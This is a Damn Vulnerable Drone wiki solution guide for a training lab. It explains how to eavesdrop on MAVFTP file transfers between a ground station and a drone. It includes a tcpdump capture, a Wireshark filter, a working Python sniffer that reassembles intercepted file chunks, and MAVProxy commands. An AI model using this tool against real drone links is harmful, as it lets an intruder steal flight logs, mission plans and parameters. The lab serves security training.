# FTP Eavesdropping

**Category:** Exfiltration

**Tagline:** *Intercepting MAVFTP file transfers between the Ground Control Station (GCS) and the drone to access logs, missions, or parameters.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/FTP-Eavesdropping)

---

## Description

MAVFTP is a file transfer protocol built into MAVLink 2.0 that allows Ground Control Stations to upload or download files from a drone's onboard storage — including mission files, tlogs, and flight parameters. These transfers occur over MAVLink message type `FILE_TRANSFER_PROTOCOL`.

An attacker on the telemetry link can passively monitor and reconstruct file transfers by parsing `FILE_TRANSFER_PROTOCOL` messages in real-time. In some cases, the attacker can reconstruct entire `.BIN` logs, parameter files, or mission plans without ever directly interacting with the drone.

---

## Resources

- [MAVLink FILE_TRANSFER_PROTOCOL](https://mavlink.io/en/messages/common.html#FILE_TRANSFER_PROTOCOL)
- [MAVProxy: MAVFTP Module](https://github.com/ArduPilot/MAVProxy/blob/master/MAVProxy/modules/mavproxy_mavftp.py)
- Wireshark with MAVLink dissector
- MAVLink Inspector (in QGroundControl)

---

## Solution Guide

### Step 1. Setup Packet Capture on the MAVLink Link

If the drone is communicating over UDP (e.g., `14550`), use tcpdump or Wireshark to capture all traffic:

```bash
# Capture all MAVLink traffic to a file
sudo tcpdump -i any udp port 14550 -w mavlink_capture.pcap
```

### Step 2. Filter for FILE_TRANSFER_PROTOCOL Messages

In Wireshark, apply this filter after loading the pcap:
```
mavlink_proto.msgid == 110
```

`110` is the message ID for `FILE_TRANSFER_PROTOCOL`.

### Step 3. Parse and Reconstruct File Transfers with Python

```python
from pymavlink import mavutil
import struct

def sniff_mavftp(bind_ip='0.0.0.0', port=14550):
    conn = mavutil.mavlink_connection(f'udpin:{bind_ip}:{port}')
    print(f"Listening for MAVFTP on {bind_ip}:{port}")

    file_data = {}

    while True:
        msg = conn.recv_match(type='FILE_TRANSFER_PROTOCOL', blocking=True)
        if msg:
            payload = msg.payload
            # MAVFTP payload structure:
            # [0] sequence (uint16)
            # [2] session (uint8)
            # [3] opcode (uint8)
            # [4] size (uint8)
            # [5] req_opcode (uint8)
            # [6] burst_complete (uint8)
            # [7] padding (uint8)
            # [8:12] offset (uint32)
            # [12:] data
            opcode = payload[3]
            size = payload[4]
            offset = struct.unpack('<I', bytes(payload[8:12]))[0]
            data = bytes(payload[12:12+size])

            if opcode == 6:  # ReadFile response
                print(f"Received file chunk: offset={offset}, size={size}")
                file_data[offset] = data

sniff_mavftp()
```

### Step 4. Trigger MAVFTP via MAVProxy to Generate Traffic

```bash
mavproxy.py --master=tcp:10.13.0.3:5760
> module load mavftp
> ftp list /APM/logs
> ftp get /APM/logs/1.BIN
```
